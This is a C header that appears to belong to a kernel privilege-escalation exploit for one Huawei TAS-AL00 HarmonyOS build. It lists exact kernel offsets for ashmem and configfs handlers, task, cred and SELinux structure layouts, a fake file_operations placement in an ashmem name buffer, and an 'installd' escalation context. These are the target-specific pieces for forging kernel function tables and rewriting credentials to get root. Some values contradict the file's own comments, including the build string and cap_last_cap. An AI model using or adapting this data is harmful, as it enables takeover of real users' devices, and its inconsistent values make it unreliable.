#ifndef TAS305_TARGET_H
#define TAS305_TARGET_H

#include <stdint.h>

/* Exact target: TAS-AL00 103.0.0.305C00, Image SHA-256
 * 98B876FE6C5B05A1C8012005598716E15E2F580AFCCDE26BAF3C3C52931F6B93.
 * All values below are Image-relative offsets from _text. */
#define TAS305_BUILD "104.2.0.120SP1C00"
#define TAS305_FINGERPRINT \
    "HUAWEI/TAS-AL00/HWTAS:12/HUAWEITAS-AL00/104.2.0.120SP1C00:user/release-keys"
#define TAS305_PROC_VERSION \
    "Linux version 5.10.43 (HarmonyOS@localhost) (Android (7485623, based on r416183b1) " \
    "clang version 12.0.7 (https://android.googlesource.com/toolchain/llvm-project " \
    "c935d99d7cf2016289302412d708641d52d2f7ee), LLD 12.0.7 " \
    "(/buildbot/src/android/llvm-r416183/out/llvm-project/lld " \
    "c935d99d7cf2016289302412d708641d52d2f7ee)) #1 SMP PREEMPT Wed May 22 11:16:32 CST 2024"
#define OFF_ASHMEM_MISC                 0x03b02978ULL
#define OFF_ASHMEM_MISC_FOPS            (OFF_ASHMEM_MISC + 0x10ULL)
#define OFF_ASHMEM_FOPS                 0x02ecebf8ULL

#define OFF_CONFIGFS_READ_FILE_CFI      0x02420bfcULL
#define OFF_CONFIGFS_WRITE_BIN_CFI      0x02420f80ULL
#define OFF_NOOP_LLSEEK_CFI             0x02411754ULL
#define OFF_ASHMEM_LLSEEK_CFI           0x024117bcULL
#define OFF_ASHMEM_READ_ITER_CFI        0x02412758ULL
#define OFF_ASHMEM_IOCTL_CFI            0x0242859cULL
#define OFF_COMPAT_ASHMEM_IOCTL_CFI     0x024285a0ULL
#define OFF_ASHMEM_MMAP_CFI             0x0242298cULL
#define OFF_ASHMEM_OPEN_CFI             0x02428e14ULL
#define OFF_ASHMEM_RELEASE_CFI          0x02428e18ULL
#define OFF_ASHMEM_SHOW_FDINFO_CFI      0x02428e18ULL

#define OFF_ASHMEM_IOCTL                0x0110dcf8ULL
#define SIZE_ASHMEM_IOCTL               0x00000bbcULL
#define OFF_ASHMEM_IOCTL_BIND_LO        0x0110dd34ULL
#define OFF_ASHMEM_IOCTL_BIND_HI        0x0110dd6cULL

/* Exact struct file layout, confirmed by misc_open and ashmem_ioctl. */
#define FILE_FOP_OFF                    0x28ULL
#define FILE_FMODE_OFF                  0x44ULL
#define FILE_PRIVATE_DATA_OFF           0xd0ULL

#define OFF_SELINUX_BLOB_SIZES          0x02621098ULL
#define OFF_MEMSTART_ADDR               0x02620380ULL
#define OFF_KIMAGE_VOFFSET              0x02620390ULL

/* selinuxfs /sys/fs/selinux/context path used to resolve a policy context's
 * runtime SID without assuming SID allocation order.  At SID_READY_LO the
 * exact .305 code has loaded the resolved u32 SID into x1. */
#define OFF_SEL_WRITE_CONTEXT            0x008f0984ULL
#define OFF_SEL_WRITE_CONTEXT_SID_LO     0x008f0a28ULL
#define OFF_SEL_WRITE_CONTEXT_SID_HI     0x008f0a40ULL

/* selinux_getprocattr has x22 == current task_security_struct in this
 * interval, before the "current" attribute selects the sid field at +4. */
#define OFF_SELINUX_GETPROCATTR           0x008e8f90ULL
#define OFF_TASKSEC_READY0_LO             0x008e8fe4ULL
#define OFF_TASKSEC_READY0_HI             0x008e8fe8ULL
#define OFF_TASKSEC_READY1_LO             0x008e9024ULL
#define OFF_TASKSEC_READY1_HI             0x008e90a4ULL

#define OFF_RB_ERASE                     0x00a0ab94ULL

/* task_struct, cred and SELinux blob layout recovered from the exact Image. */
#define TASK_PID_OFF                    0x640ULL
#define TASK_REAL_CRED_OFF              0x7f8ULL
#define TASK_CRED_OFF                   0x800ULL
#define TASK_COMM_OFF                   0x810ULL
#define TASK_PI_BLOCKED_ON_OFF          0x900ULL

#define CRED_UID_OFF                    0x04ULL
#define CRED_GID_OFF                    0x08ULL
#define CRED_SUID_OFF                   0x0cULL
#define CRED_SGID_OFF                   0x10ULL
#define CRED_EUID_OFF                   0x14ULL
#define CRED_EGID_OFF                   0x18ULL
#define CRED_FSUID_OFF                  0x1cULL
#define CRED_FSGID_OFF                  0x20ULL
#define CRED_SECUREBITS_OFF             0x24ULL
#define CRED_CAP_INHERITABLE_OFF        0x28ULL
#define CRED_CAP_PERMITTED_OFF          0x30ULL
#define CRED_CAP_EFFECTIVE_OFF          0x38ULL
#define CRED_CAP_BSET_OFF               0x40ULL
#define CRED_CAP_AMBIENT_OFF            0x48ULL
#define CRED_SECURITY_OFF               0x78ULL
#define CRED_SIZE                       0xa8ULL

#define SELINUX_OSID_OFF                0x00ULL
#define SELINUX_SID_OFF                 0x04ULL
#define SELINUX_KERNEL_SID              1U
#define SELINUX_TASKSEC_SIZE            0x18U

/* file_operations on this Huawei 5.10 build. */
#define FOPS_OWNER_OFF                  0x00U
#define FOPS_LLSEEK_OFF                 0x08U
#define FOPS_READ_OFF                   0x10U
#define FOPS_WRITE_OFF                  0x18U
#define FOPS_READ_ITER_OFF              0x20U
#define FOPS_WRITE_ITER_OFF             0x28U
#define FOPS_IOCTL_OFF                  0x50U
#define FOPS_COMPAT_IOCTL_OFF           0x58U
#define FOPS_MMAP_OFF                   0x60U
#define FOPS_OPEN_OFF                   0x70U
#define FOPS_FLUSH_OFF                  0x78U
#define FOPS_RELEASE_OFF                0x80U
#define FOPS_FASYNC_OFF                 0x90U
#define FOPS_SHOW_FDINFO_OFF            0xe0U

/* configfs_buffer fields recovered from .305 machine code. */
#define CFG_PAGE_OFF                    0x10U
#define CFG_MUTEX_OWNER_OFF             0x20U
#define CFG_NEEDS_READ_FILL_OFF         0x48U
#define CFG_READ_IN_PROGRESS_OFF        0x4cU
#define CFG_WRITE_IN_PROGRESS_OFF       0x4dU
#define CFG_BIN_BUFFER_OFF              0x50U
#define CFG_BIN_BUFFER_SIZE_OFF         0x58U
#define CFG_CB_MAX_SIZE_OFF             0x5cU

#define ASHMEM_PREFIX_LEN               11U
#define ASHMEM_NAME_LEN                 256U
/* area->name suffix begins at +0xb.  +0x13 maps the table to source index
 * eight in strscpy, so every fops qword has an independent encoding chunk.
 * The target has efficient unaligned access and no UBSAN alignment checks. */
#define FAKE_FOPS_AREA_OFF              0x13U
#define FAKE_FOPS_BLOB_OFF              (FAKE_FOPS_AREA_OFF - ASHMEM_PREFIX_LEN)
#define KBASE_FOPS_AREA_OFF             0x40U

#define TAS305_ASHMEM_IOC_TYPE          0x77U

#define TAS305_ESCALATION_CONTEXT       "u:r:installd:s0"

/* Exact initial shell credential state observed on 103.0.0.305C00.  The
 * securebits value is NOROOT|NOROOT_LOCKED|NO_SETUID_FIXUP|
 * NO_SETUID_FIXUP_LOCKED|KEEP_CAPS_LOCKED; CAP_SETGID and CAP_SETUID are
 * the only bits in the shell bounding set. */
#define TAS305_SHELL_SECUREBITS          0x2fU
#define TAS305_SHELL_CAP_BSET            0xc0ULL

/* Exact Image cap_last_cap at _text+0x02dec5dc is 0x29 (41).  The NDK
 * userspace header stops at CAP_CHECKPOINT_RESTORE (40), so the live kernel
 * value must be discovered and matched against this target-specific value. */
#define TAS305_CAP_LAST                 40U

/* Exact 39-bit arm64 virtual layout and exact Image boundaries.  The linear
 * window is deliberately narrow: vmalloc/module/ioremap addresses must never
 * be fed to the kbase __pa() gadget as if they were linear-map objects. */
#define TAS305_LINEAR_START             0xffffff8000000000ULL
#define TAS305_LINEAR_END               0xffffffc000000000ULL
#define TAS305_KIMAGE_END_OFF           0x04110000ULL
#define TAS305_KIMAGE_DATA_OFF          0x03433000ULL

extern uint64_t g_text_base;

static inline uint64_t kaddr(uint64_t image_offset) {
    return g_text_base + image_offset;
}

static inline int tas305_kernel_ptr(uint64_t value) {
    return value >= 0xffff000000000000ULL &&
           value < 0xfffffffffffffffcULL;
}

#endif
